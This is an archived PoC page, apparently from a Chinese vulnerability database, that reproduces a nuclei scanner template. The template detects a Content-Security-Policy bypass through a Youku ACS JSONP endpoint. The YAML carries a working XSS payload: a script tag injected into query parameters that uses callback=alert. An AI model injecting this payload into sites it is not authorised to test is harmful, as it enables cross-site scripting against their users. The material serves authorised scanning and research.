---
title: 'youku-acs-csp-bypass: Content-Security-Policy Bypass - Youku ACS'
cve: ''
severity: 中危
type: ''
vendor: ''
product: youku-acs-csp-bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/youku-acs-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/TMupAT7yhGOFlNvLf7a9EJEYzyQetIkzRwOh1zHH_7pbhqf7ePzhSyp5v5_BaF0mps30Vl0DjP2r7drdrtlnq6IRJMTL0WJar9Zw4S4Rbvn8wTI
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/GangGreenTemperTatum/csp-auditor/blob/main/data/csp-bypass-data.tsv
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
---

# youku-acs-csp-bypass: Content-Security-Policy Bypass - Youku ACS

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TMupAT7yhGOFlNvLf7a9EJEYzyQetIkzRwOh1zHH_7pbhqf7ePzhSyp5v5_BaF0mps30Vl0DjP2r7drdrtlnq6IRJMTL0WJar9Zw4S4Rbvn8wTI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：youku-acs-csp-bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: youku-acs-csp-bypass

info:
  name: Content-Security-Policy Bypass - Youku ACS
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,youku-acs,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "youku.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: youku_acs_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://acs.youku.com/h5/mtop.youku.playlog.open.get/1.0/?jsv=2.6.1&appKey=24679788&t=1734359327631&sign=6b8f8b6abb27c68582606eed336c887d&api=mtop.youku.playlog.open.get&v=1.0&dataType=jsonp&jsonpIncPrefix=headerRecord1734359327618&type=jsonp&callback=alert&data={%22nlid%22%3A%22XlQcF5xQrCcCAWoLKdGqIOhS%22%2C%22uid%22%3A%22%22%2C%22pageLength%22%3A100%2C%22timestamp%22%3A%221734359327617%22%2C%22appKey%22%3A%22qPbb2hfIYugHjMaj%22%2C%22appName%22%3A%22pc%22%2C%22hwClass%22%3A1%2C%22deviceName%22%3A%22web%22%2C%22isPlayController%22%3A1%2C%22ccode%22%3A%220502%22%2C%22clientDrmAbility%22%3A3}"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "youku_acs_csp_xss == true"
# digest: 4a0a0047304502201e20b18134f9127f66f3241fe8a5d2e50215f744031bd7d05e1b07ec34cc68f7022100f1bb15d6af227573eb6fbcdc32bc8375b6d8b3389476b0625d7e14d363712be2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_youku-acs-csp-bypass-content-security-policy-bypass-youku-acs.yaml`](../../pocs/2025/2025_youku-acs-csp-bypass-content-security-policy-bypass-youku-acs.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/youku-acs-csp-bypass.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/GangGreenTemperTatum/csp-auditor/blob/main/data/csp-bypass-data.tsv
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
